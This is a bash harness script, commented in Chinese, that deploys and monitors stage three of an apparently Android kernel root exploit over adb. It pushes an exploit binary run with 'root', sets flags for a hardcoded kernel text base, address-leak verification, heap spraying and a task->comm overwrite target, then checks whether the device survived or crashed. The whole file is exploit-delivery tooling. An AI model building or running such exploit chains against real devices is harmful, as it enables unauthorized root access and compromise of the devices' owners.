#!/bin/bash
# stage3：pselect 紧凑载体（CLEAN_PS）。靶默认 task->comm（无害可观测），ALIVE ⇒ 载体与链都健康
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p26}
REL=${REL:-0x800}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=3000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN_PS=1 G12_MC_TASKREL=$REL G12_TRIG_N=1 G12_NO_EXIT=1 G12_SPRAY_LOOP=3 G12_PS_MARK=1 G12_PS_NFDS=128"
wait_up(){ for i in $(seq 1 60); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 10; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
[ -f "$BIN" ] || { echo "BIN exists? NO: $BIN"; exit 1; }   # BIN exists guard
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
echo "comm_before=$(timeout 15 $ADB shell 'cat /proc/$(pidof glfZ 2>/dev/null|cut -d" " -f1)/comm 2>/dev/null' 2>/dev/null|tr -d '\r')"
timeout 30 $ADB shell "cd /data/local/tmp && nohup sh -c '$ENVS ./glfZ root >/dev/null 2>&1' >/dev/null 2>&1 &" >/dev/null 2>&1
for k in $(seq 1 20); do
  sleep 5
  M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  P=$(timeout 10 $ADB shell 'pidof glfZ' 2>/dev/null|tr -d '\r')
  C=$(timeout 10 $ADB shell 'cat /proc/'"${P%% *}"'/comm 2>/dev/null' 2>/dev/null|tr -d '\r')
  [ -n "$M" ] && echo "[t=$((k*5))s] ${M: -140}"
  [ -n "$P" ] && echo "   pid=$P comm='$C'"
  case "$M" in *"clean-ps"*|*"park"*) break;; esac
done
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage3] $V U0=$U0 U1=$U1"
